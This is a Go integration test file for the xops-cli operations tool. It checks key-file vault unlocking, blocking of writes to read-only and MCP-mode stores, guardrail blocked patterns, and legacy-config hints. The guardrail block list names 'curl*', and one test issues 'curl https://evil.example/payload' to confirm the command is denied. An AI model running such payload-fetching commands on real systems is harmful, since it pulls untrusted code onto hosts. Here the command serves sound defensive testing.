package main

import (
	"bytes"
	"context"
	"crypto/rand"
	jsonv2 "encoding/json/v2"
	"errors"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"go.uber.org/goleak"

	"github.com/wentf9/xops-cli/core/domain/execution"
	"github.com/wentf9/xops-cli/core/domain/pathalg"
	"github.com/wentf9/xops-cli/core/domain/secret"
	"github.com/wentf9/xops-cli/core/engine"
	"github.com/wentf9/xops-cli/core/osfs"
	"github.com/wentf9/xops-cli/core/ports"
	"github.com/wentf9/xops-cli/internal/entry/cli"
	"github.com/wentf9/xops-cli/internal/host/pathwire"
	"github.com/wentf9/xops-cli/internal/host/sys"
	"github.com/wentf9/xops-cli/internal/host/vault/offline"
)

func TestVaultKeyFileControlRouterExecutionAndBlockedPatterns(t *testing.T) {
	defer goleak.VerifyNone(t)
	homeDir, xopsHome := setupIsolatedRootEnv(t)
	ctx := context.Background()

	keyDir, err := homeDir.JoinComponent("keys")
	if err != nil {
		t.Fatalf("JoinComponent(keys): %v", err)
	}
	writeOwnerOnlySecretFile(t, keyDir, "auto.key", random32Bytes(t))

	kfVaultDir, err := xopsHome.JoinComponent("vault_auto")
	if err != nil {
		t.Fatalf("JoinComponent(vault_auto): %v", err)
	}
	kfDest, _ := pathalg.ParseLocalRootedDest("auto.key")
	seedKeyFileVault(t, ctx, kfVaultDir, keyDir, kfDest, "auto_kf", "db_pass", "KeyFile!Secret#9921")

	cfgYAML := `version: 2
vault:
  default_store: auto_kf
  stores:
    auto_kf:
      kind: offline_aead
      path: vault_auto
      unlock: key_file
      key_file: ~/keys/auto.key
      prompt_timeout: 5s
      unlock_timeout: 5s
    ro_pass:
      kind: offline_aead
      path: vault_ro
      unlock: passphrase
      read_only: true
      non_interactive: true
policy:
  cli_default: direct_operator
  mcp_default: strict_agent
  guardrail:
    blocked_patterns:
      - "*.sh"
      - "curl*"
execution:
  launch_dialect: posix
  interpreter: bash
  login: login
`
	writeConfigYAML(t, xopsHome, cfgYAML)

	assertM2CLIVaultExecutionAndGuardrail(t, ctx)
	assertM2MCPReadOnlyVaultAndDefaultIdleTTL(t, ctx)
	assertZeroRemainingLocks(t, xopsHome)
}

func assertM2CLIVaultExecutionAndGuardrail(t *testing.T, ctx context.Context) {
	t.Helper()
	rt, err := wireRuntime(ctx, cli.EngineInitOptions{}, runtimeModeCLI, strings.NewReader(""), io.Discard)
	if err != nil {
		t.Fatalf("wireRuntime(CLI): %v", err)
	}
	defer func() {
		if cErr := rt.Close(ctx); cErr != nil {
			t.Errorf("rt.Close(CLI): %v", cErr)
		}
	}()

	if rt.engineCfg.Vault.ControlRouter == nil {
		t.Fatal("engine.Config.VaultControlRouter 必须非 nil")
	}
	wantControlled := []string{"auto_kf", "ro_pass"}
	if got := rt.engine.Vault().ControlledStores(); !slices.Equal(got, wantControlled) {
		t.Fatalf("Engine.ControlledStores 失配: got=%v want=%v", got, wantControlled)
	}

	ref, _ := secret.NewRef("auto_kf", "db_pass")
	var matched bool
	if err := rt.vaultRouter.WithSecret(ctx, ref, func(box *secret.SecretBox) error {
		return secret.WithBytes([]byte("KeyFile!Secret#9921"), func(want *secret.SecretBox) error {
			matched = box.Equal(want)
			return nil
		})
	}); err != nil || !matched {
		t.Fatalf("key_file 自动解锁读取凭据失败: err=%v matched=%v", err, matched)
	}

	roRef, _ := secret.NewRef("ro_pass", "item1")
	putErr := secret.WithBytes([]byte("blocked-write"), func(box *secret.SecretBox) error {
		return rt.vaultRouter.PutAndVerify(ctx, roRef, box)
	})
	if !errors.Is(putErr, ports.ErrPermissionDenied) {
		t.Fatalf("read_only 存储写入必须返回 ErrPermissionDenied，实际=%v", putErr)
	}
	if delErr := rt.vaultRouter.Delete(ctx, roRef); !errors.Is(delErr, ports.ErrPermissionDenied) {
		t.Fatalf("read_only 存储删除必须返回 ErrPermissionDenied，实际=%v", delErr)
	}

	vRep, err := rt.engine.Vault().VaultDoctor(ctx, engine.VaultDoctorRequest{SkipSecretProbe: true})
	if err != nil {
		t.Fatalf("VaultDoctor: %v", err)
	}
	if _, ok := vRep.StoreStatuses["auto_kf"]; !ok {
		t.Fatalf("VaultDoctor 缺少 auto_kf 状态: %+v", vRep.StoreStatuses)
	}
	if _, ok := vRep.StoreStatuses["ro_pass"]; !ok {
		t.Fatalf("VaultDoctor 缺少 ro_pass 状态: %+v", vRep.StoreStatuses)
	}
	assertM2CLIDefaultExecutionAndBlockedPatterns(t, ctx, rt)
}

func assertM2CLIDefaultExecutionAndBlockedPatterns(t *testing.T, ctx context.Context, rt *wiredRuntime) {
	t.Helper()
	defExec, hasExec := rt.engineCfg.Storage.DefaultExecution.Get()
	if !hasExec || defExec.Dialect() != execution.DialectPOSIX || defExec.Interpreter() != execution.InterpreterBash || defExec.LoginMode() != execution.LoginModeLogin {
		t.Fatalf("engine.Config.DefaultExecution 失配: has=%v prof=%+v", hasExec, defExec)
	}
	if !slices.Equal(rt.engineCfg.Security.Guardrail.BlockedPatterns, []string{"*.sh", "curl*"}) {
		t.Fatalf("Guardrail.BlockedPatterns 失配: %v", rt.engineCfg.Security.Guardrail.BlockedPatterns)
	}
	_, execErr := rt.engine.Session().Exec(ctx, engine.ExecRequest{
		TargetSpec: "deploy@127.0.0.1:1",
		Command:    "curl https://evil.example/payload",
	})
	if !errors.Is(execErr, engine.ErrAuthorizationDenied) {
		t.Fatalf("blocked_patterns 命中命令必须返回 ErrAuthorizationDenied，实际=%v", execErr)
	}
}

func assertM2MCPReadOnlyVaultAndDefaultIdleTTL(t *testing.T, ctx context.Context) {
	t.Helper()
	rt, err := wireRuntime(ctx, cli.EngineInitOptions{}, runtimeModeMCP, strings.NewReader(""), io.Discard)
	if err != nil {
		t.Fatalf("wireRuntime(MCP): %v", err)
	}
	defer func() {
		if cErr := rt.Close(ctx); cErr != nil {
			t.Errorf("rt.Close(MCP): %v", cErr)
		}
	}()

	if rt.engineCfg.Runtime.OperatorReadFS != nil || rt.engineCfg.Runtime.Interaction != nil || rt.engineCfg.Runtime.Terminal != nil {
		t.Fatal("MCP 模式严禁注入 OperatorReadFS/Interaction/Terminal")
	}

	ref, _ := secret.NewRef("auto_kf", "db_pass")
	var matched bool
	if err := rt.vaultRouter.WithSecret(ctx, ref, func(box *secret.SecretBox) error {
		return secret.WithBytes([]byte("KeyFile!Secret#9921"), func(want *secret.SecretBox) error {
			matched = box.Equal(want)
			return nil
		})
	}); err != nil || !matched {
		t.Fatalf("MCP 模式 key_file 只读自动解锁失败: err=%v matched=%v", err, matched)
	}
	writeErr := secret.WithBytes([]byte("mcp-forbidden-write"), func(box *secret.SecretBox) error {
		return rt.vaultRouter.PutAndVerify(ctx, ref, box)
	})
	if !errors.Is(writeErr, ports.ErrPermissionDenied) {
		t.Fatalf("MCP 模式必须阻断 Vault 写入，实际=%v", writeErr)
	}
	if delErr := rt.vaultRouter.Delete(ctx, ref); !errors.Is(delErr, ports.ErrPermissionDenied) {
		t.Fatalf("MCP 模式必须阻断 Vault 删除，实际=%v", delErr)
	}

	ctrl, err := rt.engineCfg.Vault.ControlRouter.ControlFor("auto_kf")
	if err != nil {
		t.Fatalf("ControlFor(auto_kf): %v", err)
	}
	offV, ok := ctrl.(*offline.Vault)
	if !ok {
		t.Fatalf("auto_kf 控制器类型应为 *offline.Vault，实际=%T", ctrl)
	}
	if offV.UnlockIdleTTL() != defaultMCPKeyFileIdleTTL || !offV.ReadOnly() || !offV.NonInteractive() {
		t.Fatalf("MCP 离线库默认安全参数异常: ttl=%v ro=%v nonInter=%v", offV.UnlockIdleTTL(), offV.ReadOnly(), offV.NonInteractive())
	}
}

func TestLegacyConfigStatOnlyHintAndDoctor(t *testing.T) {
	defer goleak.VerifyNone(t)
	t.Run("xops_home_legacy_file", func(t *testing.T) {
		_, xopsHome := setupIsolatedRootEnv(t)
		t.Setenv("XOPS_CONFIG_DIR", "")
		assertLegacyConfigEndToEnd(t, xopsHome, xopsHome)
	})
	t.Run("xops_config_dir_legacy_file", func(t *testing.T) {
		_, xopsHome := setupIsolatedRootEnv(t)
		legacyDirRaw := filepath.Join(t.TempDir(), "legacy-cfg-dir")
		legacyDir, err := pathalg.ParseLocalDir(legacyDirRaw)
		if err != nil {
			t.Fatalf("ParseLocalDir(legacyDir): %v", err)
		}
		if err := osfs.NewScopedRootFS().EnsureRoot(legacyDir, 0o700); err != nil {
			t.Fatalf("EnsureRoot(legacyDir): %v", err)
		}
		t.Setenv("XOPS_CONFIG_DIR", legacyDirRaw)
		assertLegacyConfigEndToEnd(t, xopsHome, legacyDir)
	})
}

func assertLegacyConfigEndToEnd(t *testing.T, xopsHome, legacyDir pathalg.LocalDir) {
	t.Helper()
	rawCorrupt := []byte(":::not-valid-yaml\x00[[legacy-never-read\n")
	legacyNative := filepath.Join(filepath.FromSlash(legacyDir.String()), "xops_config.yaml")
	if err := os.WriteFile(legacyNative, rawCorrupt, 0o600); err != nil {
		t.Fatalf("WriteFile(xops_config.yaml): %v", err)
	}
	wantHintPath := pathwire.JoinLocalDirDestString(legacyDir, mustRootedDest(t, "xops_config.yaml"))

	assertLegacyMissingConfigHardBlock(t, wantHintPath)

	afterBytes, err := os.ReadFile(legacyNative)
	if err != nil || !bytes.Equal(afterBytes, rawCorrupt) {
		t.Fatalf("xops_config.yaml 内容遭到修改或丢失: err=%v got=%q", err, string(afterBytes))
	}
	if _, lErr := os.Stat(legacyNative + ".lock"); !errors.Is(lErr, os.ErrNotExist) {
		t.Fatalf("不得对 xops_config.yaml 创建旁路锁文件: statErr=%v", lErr)
	}

	writeConfigYAML(t, xopsHome, "version: 2\ninventory: {}\n")
	var postOut, postErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{"--lang", "en", "hosts", "list"}, strings.NewReader(""), &postOut, &postErr); code != 0 || postErr.Len() != 0 {
		t.Fatalf("config.yaml 存在后不得再提示旧配置: code=%d stderr=%q", code, postErr.String())
	}
	assertDoctorLegacyFinding(t, wantHintPath)
	afterBytes2, err := os.ReadFile(legacyNative)
	if err != nil || !bytes.Equal(afterBytes2, rawCorrupt) {
		t.Fatalf("doctor 后 xops_config.yaml 内容遭到修改或丢失: err=%v got=%q", err, string(afterBytes2))
	}
	if _, lErr := os.Stat(legacyNative + ".lock"); !errors.Is(lErr, os.ErrNotExist) {
		t.Fatalf("doctor 后不得对 xops_config.yaml 创建旁路锁文件: statErr=%v", lErr)
	}
	assertZeroRemainingLocks(t, xopsHome)
}

func assertLegacyMissingConfigHardBlock(t *testing.T, wantHintPath string) {
	t.Helper()
	for _, cmdArgs := range [][]string{
		{"hosts", "list"},
		{"doctor", "--scope", "inventory"},
	} {
		assertLegacyHardBlockCommand(t, cmdArgs, wantHintPath)
	}
	var verOut, verErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{"version"}, strings.NewReader(""), &verOut, &verErr); code != 0 || verErr.Len() != 0 {
		t.Fatalf("version 不得受无配置拦截或输出迁移提示: code=%d stderr=%q", code, verErr.String())
	}
}

func assertLegacyHardBlockCommand(t *testing.T, cmdArgs []string, wantHintPath string) {
	t.Helper()
	wants := []string{"xops init", "xops-migrate", wantHintPath}
	for _, lang := range []string{"en", "zh"} {
		var outBuf, errBuf bytes.Buffer
		args := append([]string{"--lang", lang}, cmdArgs...)
		if code := runProcessWithContext(context.Background(), args, strings.NewReader(""), &outBuf, &errBuf); code != 1 {
			t.Fatalf("%v (%s) 未初始化应硬拦截返回 1: code=%d stdout=%q stderr=%q", cmdArgs, lang, code, outBuf.String(), errBuf.String())
		}
		assertContainsAllStrings(t, lang, errBuf.String(), wants)
	}
	var jsonOut, jsonErr bytes.Buffer
	jsonArgs := append(append([]string(nil), cmdArgs...), "--json")
	if code := runProcessWithContext(context.Background(), jsonArgs, strings.NewReader(""), &jsonOut, &jsonErr); code != 1 || jsonErr.Len() != 0 {
		t.Fatalf("%v --json 未初始化应返回 1 且 stderr 为空: code=%d stdout=%q stderr=%q", cmdArgs, code, jsonOut.String(), jsonErr.String())
	}
	var env struct {
		OK        bool   `json:"ok"`
		ExitCode  int    `json:"exit_code"`
		ErrorCode string `json:"error_code"`
		Error     string `json:"error"`
	}
	if err := jsonv2.Unmarshal(jsonOut.Bytes(), &env); err != nil || env.OK || env.ExitCode != 1 || env.ErrorCode != "not_configured" {
		t.Fatalf("%v --json 硬拦截信封失配: err=%v env=%+v raw=%q", cmdArgs, err, env, jsonOut.String())
	}
	assertContainsAllStrings(t, "json", env.Error, wants)
}

func assertContainsAllStrings(t *testing.T, label, text string, wants []string) {
	t.Helper()
	for _, want := range wants {
		if !strings.Contains(text, want) {
			t.Fatalf("%s 缺少 %q: got=%q", label, want, text)
		}
	}
}

func assertDoctorLegacyFinding(t *testing.T, wantHintPath string) {
	t.Helper()
	var docENOut, docENErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{
		"--lang",
		"en",
		"doctor",
		"--scope",
		"inventory",
	}, strings.NewReader(""), &docENOut, &docENErr); code != 0 || docENErr.Len() != 0 {
		t.Fatalf("doctor EN 异常: code=%d stdout=%q stderr=%q", code, docENOut.String(), docENErr.String())
	}
	if !strings.Contains(docENOut.String(), "legacy_config_detected") || !strings.Contains(docENOut.String(), "xops-migrate") {
		t.Fatalf("doctor EN 缺少 legacy_config_detected: %q", docENOut.String())
	}

	var docZHOut, docZHErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{
		"--lang",
		"zh",
		"doctor",
		"--scope",
		"inventory",
	}, strings.NewReader(""), &docZHOut, &docZHErr); code != 0 || docZHErr.Len() != 0 {
		t.Fatalf("doctor ZH 异常: code=%d stdout=%q stderr=%q", code, docZHOut.String(), docZHErr.String())
	}
	if !strings.Contains(docZHOut.String(), "legacy_config_detected") || !strings.Contains(docZHOut.String(), "旧版配置文件") {
		t.Fatalf("doctor ZH 缺少中文本地化 finding: %q", docZHOut.String())
	}
	assertDoctorLegacyJSONFinding(t, wantHintPath)
}

func assertDoctorLegacyJSONFinding(t *testing.T, wantHintPath string) {
	t.Helper()
	var docJSONOut, docJSONErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{
		"doctor",
		"--scope",
		"inventory",
		"--json",
	}, strings.NewReader(""), &docJSONOut, &docJSONErr); code != 0 || docJSONErr.Len() != 0 {
		t.Fatalf("doctor JSON 异常: code=%d stdout=%q stderr=%q", code, docJSONOut.String(), docJSONErr.String())
	}
	var parsed struct {
		OK        bool `json:"ok"`
		Inventory struct {
			Findings []struct {
				Severity string `json:"severity"`
				Code     string `json:"code"`
				Subject  string `json:"subject"`
			} `json:"findings"`
		} `json:"inventory"`
	}
	if err := jsonv2.Unmarshal(docJSONOut.Bytes(), &parsed); err != nil {
		t.Fatalf("Unmarshal doctor JSON 失败: %v raw=%q", err, docJSONOut.String())
	}
	for _, f := range parsed.Inventory.Findings {
		if f.Code == "legacy_config_detected" && f.Severity == "warn" && f.Subject == wantHintPath {
			return
		}
	}
	t.Fatalf("doctor JSON 缺少期望 legacy_config_detected finding: wantPath=%q findings=%+v", wantHintPath, parsed.Inventory.Findings)
}

func random32Bytes(t *testing.T) []byte {
	t.Helper()
	b := make([]byte, offline.KeyFileBytes)
	if _, err := io.ReadFull(rand.Reader, b); err != nil {
		t.Fatalf("rand.Read: %v", err)
	}
	return b
}

func mustRootedDest(t *testing.T, raw string) pathalg.LocalRootedDest {
	t.Helper()
	d, err := pathalg.ParseLocalRootedDest(raw)
	if err != nil {
		t.Fatalf("ParseLocalRootedDest(%q): %v", raw, err)
	}
	return d
}

func writeOwnerOnlySecretFile(t *testing.T, dir pathalg.LocalDir, name string, data []byte) string {
	t.Helper()
	rootFS := osfs.NewScopedRootFS()
	if err := rootFS.EnsureRoot(dir, 0o700); err != nil {
		t.Fatalf("EnsureRoot(%s): %v", dir, err)
	}
	dest := mustRootedDest(t, name)
	if err := rootFS.WithRoot(dir, func(root ports.RootHandle) error {
		return root.AtomicReplace(dest, 0o600, func(w io.Writer) error {
			_, wErr := w.Write(data)
			return wErr
		})
	}); err != nil {
		t.Fatalf("写入私密文件 %s 失败: %v", name, err)
	}
	return pathwire.JoinLocalDirDestString(dir, dest)
}

func writeConfigYAML(t *testing.T, xopsHome pathalg.LocalDir, content string) {
	t.Helper()
	rootFS := osfs.NewScopedRootFS()
	dest := mustRootedDest(t, "config.yaml")
	if err := rootFS.WithRoot(xopsHome, func(root ports.RootHandle) error {
		return root.AtomicReplace(dest, 0o600, func(w io.Writer) error {
			_, wErr := io.WriteString(w, content)
			return wErr
		})
	}); err != nil {
		t.Fatalf("写入 config.yaml 失败: %v", err)
	}
}

func seedKeyFileVault(
	t *testing.T,
	ctx context.Context,
	vaultDir, keyDir pathalg.LocalDir,
	keyDest pathalg.LocalRootedDest,
	storeName, itemName, secretVal string,
) {
	t.Helper()
	v, err := offline.NewVault(offline.Spec{
		ScopedFS:   osfs.NewScopedRootFS(),
		RootDir:    vaultDir,
		Entropy:    sys.NewCryptoEntropy(),
		Clock:      sys.NewSystemClock(),
		StoreNames: []string{storeName},
		UnlockMode: offline.UnlockModeKeyFile,
		KeyFile: offline.KeyFileSpec{
			ScopedFS: osfs.NewScopedRootFS(),
			RootDir:  keyDir,
			FileName: keyDest,
		},
	})
	if err != nil {
		t.Fatalf("offline.NewVault(seed): %v", err)
	}
	defer func() { _ = v.Lock(context.Background()) }()
	if err := v.InitWithKeyFile(ctx); err != nil {
		t.Fatalf("InitWithKeyFile: %v", err)
	}
	ref, err := secret.NewRef(storeName, itemName)
	if err != nil {
		t.Fatalf("secret.NewRef: %v", err)
	}
	if err := secret.WithBytes([]byte(secretVal), func(box *secret.SecretBox) error {
		return v.PutAndVerify(ctx, ref, box)
	}); err != nil {
		t.Fatalf("PutAndVerify: %v", err)
	}
}
